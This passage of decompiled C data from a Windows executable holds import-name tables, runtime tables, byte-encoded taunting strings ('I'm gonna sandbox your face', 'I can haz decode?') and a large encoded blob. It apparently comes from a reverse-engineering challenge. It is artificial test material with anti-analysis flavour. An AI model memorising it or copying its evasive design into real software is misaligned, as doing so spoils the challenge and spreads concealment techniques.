  80, 114, 111, 99, 65, 100, 100, 114, 101, 115, 115, 0, 0, 24, 2, 71, 101, 116, 77, 111, 100, 117, 108, 101, 72, 97, 110, 100, 108, 101, 87, 
  0, 0, 202, 0, 68, 101, 99, 111, 100, 101, 80, 111, 105, 110, 116, 101, 114, 0, 37, 5, 87, 114, 105, 116, 101, 70, 105, 108, 101, 0, 100, 2, 
  71, 101, 116, 83, 116, 100, 72, 97, 110, 100, 108, 101, 0, 0, 20, 2, 71, 101, 116, 77, 111, 100, 117, 108, 101, 70, 105, 108, 101, 78, 97, 
  109, 101, 87, 0, 0, 205, 2, 72, 101, 97, 112, 67, 114, 101, 97, 116, 101, 0, 0, 234, 0, 69, 110, 99, 111, 100, 101, 80, 111, 105, 110, 116, 
  101, 114, 0, 207, 2, 72, 101, 97, 112, 70, 114, 101, 101, 0, 0, 229, 1, 71, 101, 116, 70, 105, 108, 101, 65, 116, 116, 114, 105, 98, 117, 
  116, 101, 115, 65, 0, 0, 238, 0, 69, 110, 116, 101, 114, 67, 114, 105, 116, 105, 99, 97, 108, 83, 101, 99, 116, 105, 111, 110, 0, 0, 57, 3, 
  76, 101, 97, 118, 101, 67, 114, 105, 116, 105, 99, 97, 108, 83, 101, 99, 116, 105, 111, 110, 0, 0, 227, 2, 73, 110, 105, 116, 105, 97, 108, 
  105, 122, 101, 67, 114, 105, 116, 105, 99, 97, 108, 83, 101, 99, 116, 105, 111, 110, 65, 110, 100, 83, 112, 105, 110, 67, 111, 117, 110, 116, 
  0, 24, 4, 82, 116, 108, 85, 110, 119, 105, 110, 100, 0, 17, 5, 87, 105, 100, 101, 67, 104, 97, 114, 84, 111, 77, 117, 108, 116, 105, 66, 121, 
  116, 101, 0, 154, 1, 71, 101, 116, 67, 111, 110, 115, 111, 108, 101, 67, 80, 0, 0, 172, 1, 71, 101, 116, 67, 111, 110, 115, 111, 108, 101, 
  77, 111, 100, 101, 0, 0, 152, 2, 71, 101, 116, 84, 105, 109, 101, 90, 111, 110, 101, 73, 110, 102, 111, 114, 109, 97, 116, 105, 111, 110, 0, 
  0, 82, 0, 67, 108, 111, 115, 101, 72, 97, 110, 100, 108, 101, 0, 177, 3, 82, 97, 105, 115, 101, 69, 120, 99, 101, 112, 116, 105, 111, 110, 0, 
  0, 19, 2, 71, 101, 116, 77, 111, 100, 117, 108, 101, 70, 105, 108, 101, 78, 97, 109, 101, 65, 0, 0, 97, 1, 70, 114, 101, 101, 69, 110, 118, 
  105, 114, 111, 110, 109, 101, 110, 116, 83, 116, 114, 105, 110, 103, 115, 87, 0, 218, 1, 71, 101, 116, 69, 110, 118, 105, 114, 111, 110, 109, 
  101, 110, 116, 83, 116, 114, 105, 110, 103, 115, 87, 0, 0, 111, 4, 83, 101, 116, 72, 97, 110, 100, 108, 101, 67, 111, 117, 110, 116, 0, 0, 
  243, 1, 71, 101, 116, 70, 105, 108, 101, 84, 121, 112, 101, 0, 99, 2, 71, 101, 116, 83, 116, 97, 114, 116, 117, 112, 73, 110, 102, 111, 87, 
  0, 209, 0, 68, 101, 108, 101, 116, 101, 67, 114, 105, 116, 105, 99, 97, 108, 83, 101, 99, 116, 105, 111, 110, 0, 197, 4, 84, 108, 115, 65, 
  108, 108, 111, 99, 0, 0, 199, 4, 84, 108, 115, 71, 101, 116, 86, 97, 108, 117, 101, 0, 200, 4, 84, 108, 115, 83, 101, 116, 86, 97, 108, 117, 
  101, 0, 198, 4, 84, 108, 115, 70, 114, 101, 101, 0, 239, 2, 73, 110, 116, 101, 114, 108, 111, 99, 107, 101, 100, 73, 110, 99, 114, 101, 109, 
  101, 110, 116, 0, 0, 197, 1, 71, 101, 116, 67, 117, 114, 114, 101, 110, 116, 84, 104, 114, 101, 97, 100, 73, 100, 0, 0, 235, 2, 73, 110, 116, 
  101, 114, 108, 111, 99, 107, 101, 100, 68, 101, 99, 114, 101, 109, 101, 110, 116, 0, 0, 167, 3, 81, 117, 101, 114, 121, 80, 101, 114, 102, 
  111, 114, 109, 97, 110, 99, 101, 67, 111, 117, 110, 116, 101, 114, 0, 147, 2, 71, 101, 116, 84, 105, 99, 107, 67, 111, 117, 110, 116, 0, 0, 
  193, 1, 71, 101, 116, 67, 117, 114, 114, 101, 110, 116, 80, 114, 111, 99, 101, 115, 115, 73, 100, 0, 63, 3, 76, 111, 97, 100, 76, 105, 98, 
  114, 97, 114, 121, 87, 0, 0, 178, 4, 83, 108, 101, 101, 112, 0, 223, 1, 71, 101, 116, 69, 120, 105, 116, 67, 111, 100, 101, 80, 114, 111, 99, 
  101, 115, 115, 0, 0, 249, 4, 87, 97, 105, 116, 70, 111, 114, 83, 105, 110, 103, 108, 101, 79, 98, 106, 101, 99, 116, 0, 164, 0, 67, 114, 101, 
  97, 116, 101, 80, 114, 111, 99, 101, 115, 115, 65, 0, 0, 114, 1, 71, 101, 116, 67, 80, 73, 110, 102, 111, 0, 104, 1, 71, 101, 116, 65, 67, 
  80, 0, 0, 55, 2, 71, 101, 116, 79, 69, 77, 67, 80, 0, 0, 10, 3, 73, 115, 86, 97, 108, 105, 100, 67, 111, 100, 101, 80, 97, 103, 101, 0, 136, 
  0, 67, 114, 101, 97, 116, 101, 70, 105, 108, 101, 65, 0, 102, 4, 83, 101, 116, 70, 105, 108, 101, 80, 111, 105, 110, 116, 101, 114, 0, 0, 36, 
  5, 87, 114, 105, 116, 101, 67, 111, 110, 115, 111, 108, 101, 87, 0, 103, 3, 77, 117, 108, 116, 105, 66, 121, 116, 101, 84, 111, 87, 105, 100, 
  101, 67, 104, 97, 114, 0, 135, 4, 83, 101, 116, 83, 116, 100, 72, 97, 110, 100, 108, 101, 0, 0, 87, 1, 70, 108, 117, 115, 104, 70, 105, 108, 
  101, 66, 117, 102, 102, 101, 114, 115, 0, 0, 4, 3, 73, 115, 80, 114, 111, 99, 101, 115, 115, 111, 114, 70, 101, 97, 116, 117, 114, 101, 80, 
  114, 101, 115, 101, 110, 116, 0, 212, 2, 72, 101, 97, 112, 83, 105, 122, 101, 0, 0, 210, 2, 72, 101, 97, 112, 82, 101, 65, 108, 108, 111, 99, 
  0, 100, 0, 67, 111, 109, 112, 97, 114, 101, 83, 116, 114, 105, 110, 103, 87, 0, 0, 86, 4, 83, 101, 116, 69, 110, 118, 105, 114, 111, 110, 
  109, 101, 110, 116, 86, 97, 114, 105, 97, 98, 108, 101, 65, 0, 45, 3, 76, 67, 77, 97, 112, 83, 116, 114, 105, 110, 103, 87, 0, 0, 105, 2, 71, 
  101, 116, 83, 116, 114, 105, 110, 103, 84, 121, 112, 101, 87, 0, 0, 83, 4, 83, 101, 116, 69, 110, 100, 79, 102, 70, 105, 108, 101, 0, 0, 74, 
  2, 71, 101, 116, 80, 114, 111, 99, 101, 115, 115, 72, 101, 97, 112, 0, 0, 192, 3, 82, 101, 97, 100, 70, 105, 108, 101, 0, 0, 143, 0, 67, 114, 
  101, 97, 116, 101, 70, 105, 108, 101, 87},
};
__declspec(align(16)) struct data_412000 data_412000 = {
  {(void *)&off_40ed3c},
  {0, 0, 0, 0, 46, 63, 65, 86, 98, 97, 100, 95, 97, 108, 108, 111, 99, 64, 115, 116, 100, 64, 64},
  {(void *)&off_40ed3c},
  {0, 0, 0, 0, 46, 63, 65, 86, 101, 120, 99, 101, 112, 116, 105, 111, 110, 64, 115, 116, 100, 64, 64},
  1,
  -1153374642,
  0x44bf19b1,
  {0},
  {1, 22, 2, 2, 3, 2, 4, 24, 5, 13, 6, 9, 7, 12, 8, 12, 9, 12, 10, 7, 11, 8, 12, 22, 13, 22, 15, 2, 16, 13, 17, 18, 18, 2, 33, 13, 53, 2, 65, 
  13, 67, 2, 80, 17, 82, 13, 83, 13, 87, 22, 89, 11, 108, 13, 109, 32, 112, 28, 114, 9, 6, 22, 128, 10, 129, 10, 130, 9, 131, 22, 132, 13, 145, 
  41, 158, 13, 161, 2, 164, 11, 167, 13, 183, 17, 206, 2, 215, 11, 1816},
  {12},
  {12},
  {8},
  {".cmd", ".bat", ".exe", ".com"},
  {(void *)&byte_51a320},
  {0},
  {(void *)&byte_51a320},
  {1, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 16, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 2, 0, 0, 0, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 2, 0, 0, 0, 2},
};
int dword_412460 = -1;
int dword_412464;
int dword_412468;
int dword_41246c = -1;
int dword_412470;
int dword_412474;
struct data_412478 data_412478 = {
  {28800},
  {1},
  {-3600},
  "PST",
  "PDT",
  {(void *)&byte_412488, (void *)&byte_4124c8},
  {(void *)&off_40ed3c},
  {0, 0, 0, 0, 46, 63, 65, 86, 116, 121, 112, 101, 95, 105, 110, 102, 111, 64, 64},
  {255, 255, 255, 255, 128, 10},
  -1,
  -1,
  {0, 1, 0, 1, 0, 0, 0, 1, 0, 1, 0, 0, 0, 1, 0, 1, 0, 1, 0, 0, 0, 1, 0, 0, 0, 1, 0, 1, 0, 1, 0, 0, 0, 1, 0, 1, 0, 1},
  {0},
  {(void *)sub_40b88f, (void *)sub_40b88f, (void *)sub_40b88f, (void *)sub_40b88f, (void *)sub_40b88f, (void *)sub_40b88f, (void *)sub_40b88f, 
  (void *)sub_40b88f, (void *)sub_40b88f, (void *)sub_40b88f},
  {0, 0, 0, 0, 0, 0, 0, 0, 2},
  {0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 0, 0, 0, 0, 0, 0, 32, 32, 32, 32, 32, 
  32, 32, 32, 32, 32, 32, 32, 32, 32, 32, 32, 32, 32, 32, 32, 32, 32, 32, 32, 32, 32, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 97, 98, 99, 100, 101, 102, 
  103, 104, 105, 106, 107, 108, 109, 110, 111, 112, 113, 114, 115, 116, 117, 118, 119, 120, 121, 122, 0, 0, 0, 0, 0, 0, 65, 66, 67, 68, 69, 70, 
  71, 72, 73, 74, 75, 76, 77, 78, 79, 80, 81, 82, 83, 84, 85, 86, 87, 88, 89, 90, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 16, 16, 16, 16, 
  16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 16, 0, 0, 0, 0, 0, 0, 32, 32, 32, 32, 32, 32, 32, 32, 32, 
  32, 32, 32, 32, 32, 32, 32, 32, 32, 32, 32, 32, 32, 32, 32, 32, 32, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 97, 98, 99, 100, 101, 
  102, 103, 104, 105, 106, 107, 108, 109, 110, 111, 112, 113, 114, 115, 116, 117, 118, 119, 120, 121, 122, 0, 0, 0, 0, 0, 0, 65, 66, 67, 68, 
  69, 70, 71, 72, 73, 74, 75, 76, 77, 78, 79, 80, 81, 82, 83, 84, 85, 86, 87, 88, 89, 90},
  (int)(void *)&byte_4126c8,
  {1, 2, 4, 8},
  {164, 3, 0, 0, 96, 130, 121, 130, 33, 0, 0, 0, 0, 0, 0, 0, 166, 223, 0, 0, 0, 0, 0, 0, 161, 165, 0, 0, 0, 0, 0, 0, 129, 159, 224, 252, 0, 0, 
  0, 0, 64, 126, 128, 252, 0, 0, 0, 0, 168, 3, 0, 0, 193, 163, 218, 163, 32, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  0, 129, 254, 0, 0, 0, 0, 0, 0, 64, 254, 0, 0, 0, 0, 0, 0, 181, 3, 0, 0, 193, 163, 218, 163, 32, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  0, 0, 0, 0, 0, 0, 0, 0, 129, 254, 0, 0, 0, 0, 0, 0, 65, 254, 0, 0, 0, 0, 0, 0, 182, 3, 0, 0, 207, 162, 228, 162, 26, 0, 229, 162, 232, 162, 
  91, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 129, 254, 0, 0, 0, 0, 0, 0, 64, 126, 161, 254, 0, 0, 0, 0, 81, 5, 0, 0, 81, 218, 94, 
  218, 32, 0, 95, 218, 106, 218, 50, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 129, 211, 216, 222, 224, 249, 0, 0, 49, 126, 129, 254, 
  0, 0, 0, 0, 254, 255, 255},
  {255},
  {67},
  {"Sun", "Mon", "Tue", "Wed", "Thu", "Fri", "Sat", "Sunday", "Monday", "Tuesday", "Wednesday", "Thursday", "Friday", "Saturday", "Jan", "Feb", 
  "Mar", "Apr", "May", "Jun", "Jul", "Aug", "Sep", "Oct", "Nov", "Dec", "January", "February", "March", "April", "May", "June", "July", 
  "August", "September", "October", "November", "December", "AM", "PM", "MM/dd/yy", "dddd, MMMM dd, yyyy", "HH:mm:ss"},
  {9, 4, 0, 0, 1},
  {(void *)&byte_40f0f0, (void *)&byte_40f0e8, (void *)&byte_40f0e0, (void *)&byte_40f0d8, (void *)&byte_40f0d0, (void *)&byte_40f0c8, 
  (void *)&byte_40f0c0, (void *)&byte_40f0b0, (void *)&byte_40f0a0, (void *)&byte_40f090, (void *)&byte_40f07c, (void *)&byte_40f068, 
  (void *)&byte_40f058, (void *)&byte_40f044, (void *)&byte_40f03c, (void *)&byte_40f034, (void *)&byte_40f02c, (void *)&byte_40f024, 
  (void *)&byte_40f01c, (void *)&byte_40f014, (void *)&byte_40f00c, (void *)&byte_40f004, (void *)&byte_40effc, (void *)&byte_40eff4, 
  (void *)&byte_40efec, (void *)&byte_40efe4, (void *)&byte_40efd4, (void *)&byte_40efc0, (void *)&byte_40efb4, (void *)&byte_40efa8, 
  (void *)&byte_40f01c, (void *)&byte_40ef9c, (void *)&byte_40ef90, (void *)&byte_40ef80, (void *)&byte_40ef6c, (void *)&byte_40ef5c, 
  (void *)&byte_40ef48, (void *)&byte_40ef34, (void *)&byte_40ef2c, (void *)&byte_40ef24, (void *)&byte_40ef10, (void *)&byte_40eee8, 
  (void *)&byte_40eed4},
  {0},
  {1},
  {(void *)&byte_412bec},
  {0},
  {(void *)&byte_412bec},
  {0},
  {(void *)&byte_412bec},
  {0},
  {(void *)&byte_412bec},
  {0},
  {(void *)&byte_412bec},
  {0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 1, 0, 0, 0, 1},
  {(void *)&dword_412ed8},
  {0},
  {(void *)&byte_40f388, (void *)&byte_40f810, (void *)&byte_40f990, (void *)&off_412bf0},
  (int)(void *)&byte_412d58,
  {(void *)&byte_412d58, (void *)&byte_4126c8},
  {0, 0, 0, 0, 32, 5, 147, 25},
  0,
  0,
  {0},
  {-1, 30, 59, 90, 120, 151, 181, 212, 243, 273, 304, 334},
  {365},
  {-1, 30, 58, 89, 119, 150, 180, 211, 242, 272, 303, 333, 364, 0, 0, 2},
  {46},
  {46},
  (int)(void *)&byte_412ed0,
  (int)(void *)&byte_51a1a0,
  (int)(void *)&byte_51a1a0,
  (int)(void *)&byte_51a1a0,
  (int)(void *)&byte_51a1a0,
  (int)(void *)&byte_51a1a0,
  (int)(void *)&byte_51a1a0,
  (int)(void *)&byte_51a1a0,
  (int)(void *)&byte_51a1a0,
  (int)(void *)&byte_51a1a0,
  {127, 127, 127, 127, 127, 127, 127, 127},
  (int)(void *)&byte_412ed4,
  (int)(void *)&byte_51a1a4,
  (int)(void *)&byte_51a1a4,
  (int)(void *)&byte_51a1a4,
  (int)(void *)&byte_51a1a4,
  (int)(void *)&byte_51a1a4,
  (int)(void *)&byte_51a1a4,
  (int)(void *)&byte_51a1a4,
};
char byte_412f38[256] = {0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  0, 0, 0, 0, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 
  2, 2, 2, 2, 2, 3, 3, 3, 3, 3, 3, 3, 3};
int dword_413038 = -2;
unsigned __int8 byte_413060[19] = {116, 104, 101, 32, 102, 105, 110, 97, 108, 32, 99, 111, 117, 110, 116, 100, 111, 119, 110};
unsigned __int8 byte_413074[13] = {111, 104, 32, 104, 97, 112, 112, 121, 32, 100, 97, 121, 122};
struct data_41308c data_41308c = {
  "omglob",
  "UNACCEPTABLE!",
  6,
  13,
  {121, 111, 117, 39, 114, 101, 32, 115, 111, 32, 98, 97, 100, 0, 0, 0, 121, 111, 117, 39, 114, 101, 32, 115, 111, 32, 103, 111, 111, 100, 0, 0, 
  13, 0, 0, 0, 14, 0, 0, 0, 1, 0, 0, 0, 1},
  {73, 39, 109, 32, 103, 111, 110, 110, 97, 32, 115, 97, 110, 100, 98, 111, 120, 32, 121, 111, 117, 114, 32, 102, 97, 99, 101},
  {0},
  {83, 97, 110, 100, 98, 111, 120, 101, 115, 32, 97, 114, 101, 32, 102, 117, 110, 32, 116, 111, 32, 112, 108, 97, 121, 32, 105, 110},
  {27, 0, 0, 0, 28},
  {83, 117, 99, 104, 32, 102, 105, 114, 101, 46, 32, 77, 117, 99, 104, 32, 98, 117, 114, 110, 46, 32, 87, 111, 119, 46},
  {0},
  {73, 32, 99, 97, 110, 32, 104, 97, 122, 32, 100, 101, 99, 111, 100, 101, 63},
  {0, 0, 0, 26, 0, 0, 0, 17},
  {9, 0, 0, 1},
  "Feel the sting of the Monarch!",
  4,
  30,
  {33, 32, 53, 48, 32, 49, 51, 51, 55},
  {0},
  {49, 51, 51, 55},
};
unsigned __int8 byte_4131bc[16] = {83, 72, 79, 80, 80, 73, 78, 71, 32, 73, 83, 32, 72, 65, 82, 68};
unsigned __int8 byte_4131cc[12] = {76, 69, 84, 83, 32, 71, 79, 32, 77, 65, 84, 72};
unsigned __int8 byte_4131f8[65537] = {93, 22, 144, 71, 4, 86, 94, 73, 36, 25, 91, 108, 215, 193, 103, 105, 167, 69, 50, 25, 47, 78, 105, 119, 9, 82, 1, 115, 100, 76, 22, 127, 92, 
  15, 0, 10, 25, 33, 17, 58, 50, 81, 122, 42, 20, 92, 109, 61, 72, 69, 102, 110, 121, 54, 19, 81, 114, 93, 71, 3, 192, 22, 115, 106, 107, 4, 
  239, 31, 79, 169, 53, 214, 31, 242, 71, 17, 196, 11, 69, 97, 32, 38, 5, 89, 102, 51, 1, 84, 55, 110, 76, 103, 43, 40, 43, 43, 107, 127, 39, 
  53, 54, 124, 86, 49, 44, 81, 92, 17, 45, 43, 49, 83, 27, 27, 28, 30, 95, 33, 55, 70, 8, 16, 110, 118, 49, 61, 111, 125, 29, 15, 73, 71, 78, 
  116, 77, 48, 144, 233, 191, 127, 120, 26, 116, 7, 116, 99, 98, 20, 144, 49, 108, 39, 44, 62, 30, 117, 61, 74, 82, 81, 38, 90, 98, 36, 65, 
  110, 108, 105, 105, 7, 7, 108, 16, 7, 100, 35, 113, 59, 83, 115, 96, 98, 101, 31, 77, 26, 90, 26, 32, 47, 89, 13, 17, 84, 88, 2, 67, 92, 11, 
  59, 9, 108, 123, 74, 91, 32, 92, 116, 110, 163, 17, 109, 50, 39, 69, 34, 106, 65, 15, 2, 108, 86, 91, 174, 28, 86, 28, 70, 109, 96, 38, 106, 
  52, 2, 56, 37, 111, 51, 27, 123, 115, 33, 56, 10, 75, 47, 74, 113, 92, 70, 0, 90, 66, 67, 94, 81, 184, 106, 1, 23, 124, 0, 9, 124, 29, 43, 
  45, 91, 210, 82, 66, 58, 126, 76, 19, 119, 111, 19, 49, 43, 71, 79, 124, 20, 21, 76, 39, 65, 64, 55, 91, 46, 64, 77, 96, 85, 201, 33, 107, 
  64, 106, 83, 35, 56, 74, 107, 58, 69, 35, 0, 0, 38, 69, 90, 109, 53, 53, 29, 78, 18, 7, 25, 115, 43, 62, 93, 100, 56, 104, 96, 38, 120, 91, 
  63, 72, 43, 4, 65, 77, 36, 102, 33, 107, 106, 114, 113, 71, 48, 81, 43, 29, 103, 39, 78, 55, 64, 28, 100, 105, 80, 69, 22, 60, 24, 81, 108, 
  45, 28, 116, 33, 47, 17, 14, 73, 32, 41, 39, 81, 73, 113, 105, 80, 36, 89, 121, 113, 105, 68, 100, 10, 17, 93, 93, 100, 117, 60, 120, 34, 36, 
  21, 110, 92, 122, 119, 127, 81, 23, 11, 124, 77, 17, 46, 55, 5, 78, 79, 66, 71, 73, 110, 28, 106, 28, 27, 165, 51, 96, 39, 40, 104, 49, 120, 
  84, 103, 1, 12, 49, 43, 96, 116, 68, 15, 49, 119, 16, 113, 77, 4, 25, 92, 30, 109, 123, 18, 108, 60, 99, 21, 36, 86, 103, 24, 18, 58, 93, 99, 
  28, 123, 71, 99, 31, 79, 70, 74, 85, 13, 5, 27, 14, 44, 35, 102, 87, 103, 74, 0, 57, 74, 86, 45, 127, 24, 122, 110, 1, 45, 82, 22, 78, 97, 
  105, 23, 8, 51, 44, 52, 19, 126, 31, 12, 64, 87, 88, 80, 6, 121, 77, 42, 122, 126, 83, 3, 56, 99, 41, 6, 68, 110, 85, 20, 39, 7, 83, 24, 7, 
  56, 35, 26, 6, 48, 96, 80, 112, 97, 139, 38, 26, 92, 229, 244, 96, 50, 18, 6, 55, 92, 15, 71, 54, 84, 2, 79, 23, 108, 4, 65, 121, 98, 50, 3, 
  66, 118, 63, 92, 63, 69, 17, 21, 107, 115, 94, 101, 123, 105, 106, 60, 37, 1, 80, 65, 101, 96, 113, 93, 96, 61, 100, 4, 123, 64, 106, 89, 89, 
  54, 35, 55, 57, 94, 71, 0, 58, 44, 24, 111, 96, 44, 70, 140, 101, 96, 27, 20, 119, 34, 110, 25, 124, 88, 72, 32, 65, 102, 33, 19, 113, 113, 
  78, 36, 69, 79, 0, 38, 54, 90, 115, 76, 84, 28, 72, 124, 21, 42, 98, 59, 103, 32, 79, 103, 25, 27, 69, 33, 75, 225, 31, 29, 73, 16, 15, 15, 
  36, 10, 83, 56, 50, 111, 52, 46, 115, 59, 10, 89, 99, 76, 105, 51, 72, 12, 97, 119, 23, 35, 71, 165, 5, 42, 63, 63, 57, 99, 64, 43, 18, 37, 
  120, 88, 81, 123, 97, 56, 21, 30, 50, 23, 16, 22, 31, 29, 64, 79, 49, 72, 59, 73, 93, 21, 21, 11, 5, 47, 37, 116, 35, 48, 29, 69, 73, 11, 4, 
  99, 100, 53, 53, 55, 87, 53, 107, 42, 9, 119, 42, 53, 93, 66, 48, 33, 60, 31, 87, 67, 174, 87, 11, 96, 8, 82, 28, 48, 60, 60, 92, 61, 84, 20, 
  105, 21, 112, 109, 65, 69, 28, 11, 0, 74, 114, 4, 26, 114, 33, 12, 66, 37, 41, 112, 9, 21, 10, 65, 57, 117, 84, 21, 80, 40, 90, 9, 66, 103, 
  38, 106, 35, 121, 27, 71, 8, 7, 88, 47, 60, 71, 51, 44, 69, 89, 99, 71, 88, 108, 119, 26, 59, 102, 77, 110, 34, 6, 22, 100, 51, 125, 45, 30, 
  60, 30, 110, 115, 108, 46, 116, 12, 16, 9, 85, 79, 83, 12, 6, 66, 73, 31, 24, 104, 121, 4, 37, 3, 62, 114, 36, 73, 85, 65, 5, 45, 125, 122, 
  53, 13, 47, 90, 7, 122, 113, 98, 101, 16, 106, 11, 67, 55, 79, 71, 60, 60, 91, 99, 113, 47, 50, 35, 124, 41, 127, 45, 99, 42, 64, 217, 127, 
  97, 35, 25, 123, 30, 1, 72, 62, 119, 13, 50, 96, 8, 55, 72, 33, 108, 95, 78, 65, 57, 98, 55, 42, 18, 115, 41, 111, 80, 40, 52, 47, 99, 73, 
  29, 99, 49, 28, 56, 37, 114, 93, 91, 10, 32, 109, 92, 34, 97, 75, 89, 52, 101, 103, 45, 107, 242, 80, 36, 23, 42, 62, 50, 47, 97, 20, 87, 2, 
  44, 10, 122, 76, 6, 37, 72, 39, 53, 76, 19, 29, 125, 30, 85, 48, 45, 107, 97, 42, 97, 98, 70, 15, 0, 91, 57, 30, 27, 29, 101, 24, 66, 83, 14, 
  79, 21, 55, 94, 94, 92, 91, 77, 125, 121, 5, 52, 27, 50, 26, 107, 39, 67, 90, 11, 98, 84, 127, 195, 83, 24, 31, 56, 91, 26, 1, 18, 67, 103, 
